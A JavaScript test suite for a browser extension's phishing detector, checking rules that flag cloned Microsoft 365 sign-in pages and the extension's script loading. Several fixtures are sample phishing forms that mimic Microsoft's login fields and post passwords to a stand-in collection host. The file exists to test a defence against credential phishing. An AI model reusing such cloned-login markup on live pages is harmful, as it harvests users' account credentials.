import assert from "node:assert/strict";
import fs from "node:fs";
import test from "node:test";
import vm from "node:vm";

const matcherSource = fs.readFileSync(
  new URL("./code-driven-match.js", import.meta.url),
  "utf8"
);
const context = { globalThis: {} };
context.globalThis = context;
vm.runInNewContext(matcherSource, context);
const { matchIndicator, elementFound } = context.CheckRuleMatch;

const phi010 = {
  id: "phi_010_aad_fingerprint",
  code_driven: true,
  code_logic: {
    type: "all_of",
    operations: [
      {
        type: "substring_count",
        substrings: ["loginfmt", "i0116", "idSIButton9"],
        min_count: 2,
      },
      {
        type: "has_but_not",
        required: ["password"],
        prohibited: ["login.microsoftonline.com"],
      },
    ],
  },
  severity: "critical",
  action: "block",
};

const phi013 = {
  id: "phi_013_form_action_mismatch",
  code_driven: true,
  code_logic: {
    type: "all_of",
    operations: [
      {
        type: "all_of",
        operations: [
          {
            type: "substring_present",
            values: ["microsoft", "office", "365"],
          },
          {
            type: "substring_present",
            values: ["password", "passwd"],
          },
          {
            type: "form_action_check",
            required_domains: ["login.microsoftonline.com"],
          },
        ],
      },
    ],
  },
  severity: "critical",
  action: "block",
};

test("code-driven indicators do not match through an empty regular expression", () => {
  const emptyRegex = new RegExp(phi010.pattern, "i");
  assert.equal(emptyRegex.test("company intranet news"), true);

  assert.equal(
    matchIndicator(phi010, {
      pageSource: "<html><body>company intranet news</body></html>",
      pageText: "company intranet news",
      url: "https://intranet.example/news",
    }),
    false
  );
});

test("phi_010 matches an AAD fingerprint only when its code logic is true", () => {
  const clone = `
    <form method="post" action="https://evil.example/collect">
      <input name="loginfmt" id="i0116">
      <input type="password" name="passwd">
      <button id="idSIButton9" type="submit">Sign in</button>
    </form>
  `;

  assert.equal(
    matchIndicator(phi010, {
      pageSource: clone,
      pageText: "Sign in password",
      url: "https://evil.example/login",
    }),
    true
  );
});

test("a documentation page that only mentions loginfmt is not a critical indicator hit", () => {
  const page =
    "<html><body>Developer notes: the Microsoft login field is named loginfmt.</body></html>";
  const ctx = {
    pageSource: page,
    pageText: "Developer notes: the Microsoft login field is named loginfmt.",
    url: "https://docs.example/notes",
  };

  assert.equal(matchIndicator(phi010, ctx), false);
  assert.equal(matchIndicator(phi013, ctx), false);
});

test("phi_013 matches a Microsoft-branded password form that posts off Microsoft", () => {
  const page = `
    <html><body>
      <h1>Microsoft 365</h1>
      <form method="post" action="https://evil.example/collect">
        <input type="password" name="passwd">
      </form>
    </body></html>
  `;
  assert.equal(
    matchIndicator(phi013, {
      pageSource: page,
      pageText: "Microsoft 365",
      url: "https://evil.example/login",
    }),
    true
  );
});

test("manifest loads the shared matcher before the content script", () => {
  const manifest = JSON.parse(
    fs.readFileSync(new URL("../manifest.json", import.meta.url), "utf8")
  );
  assert.deepEqual(manifest.content_scripts[0].js, [
    "scripts/code-driven-match.js",
    "scripts/content.js",
  ]);
});

test("content script evaluates Microsoft markers and blocks credential forms before indicator fallback", () => {
  const contentSource = fs.readFileSync(
    new URL("./content.js", import.meta.url),
    "utf8"
  );
  assert.match(contentSource, /ruleElementFound\(element, matchCtx\)/);
  assert.match(contentSource, /needsMainThreadMatcher/);
  assert.match(contentSource, /const earlyBlockingResult = runBlockingRules\(\);/);
  assert.equal(
    contentSource.includes("new RegExp(indicator.pattern, indicator.flags || \"i\")") &&
      !contentSource.includes("typeof indicator.pattern !== \"string\""),
    false
  );
});

test("remote primary markers for visible Microsoft login UX are detected", () => {
  const visible = {
    id: "ms_visible_ux_combo",
    type: "code_driven",
    code_logic: {
      type: "all_of",
      operations: [
        {
          type: "any_of",
          operations: [
            {
              type: "substring_present",
              values: ["No account? Create one"],
            },
            {
              type: "substring_present",
              values: [
                "Can't access your account",
                "Can't access your account",
                "Cant access your account",
              ],
            },
          ],
        },
        {
          type: "any_of",
          operations: [
            { type: "substring_present", values: ["Sign-in options"] },
            { type: "substring_present", values: ["Email, phone, or Skype"] },
          ],
        },
      ],
    },
  };
  const title = {
    id: "title_signin_to_your_account",
    type: "page_title",
    patterns: [
      "^Sign in to your account$",
      "^Sign in to your account\\s*[|\\-]\\s*Microsoft",
    ],
  };
  const page = `
    <html>
      <head><title>Sign in to your account</title></head>
      <body>
        <p>Can't access your account?</p>
        <p>Sign-in options</p>
      </body>
    </html>
  `;
  const ctx = {
    pageSource: page,
    pageText: "Can't access your account? Sign-in options",
    title: "Sign in to your account",
    url: "https://evil.example/login",
  };

  assert.equal(elementFound(visible, ctx), true);
  assert.equal(elementFound(title, ctx), true);
});
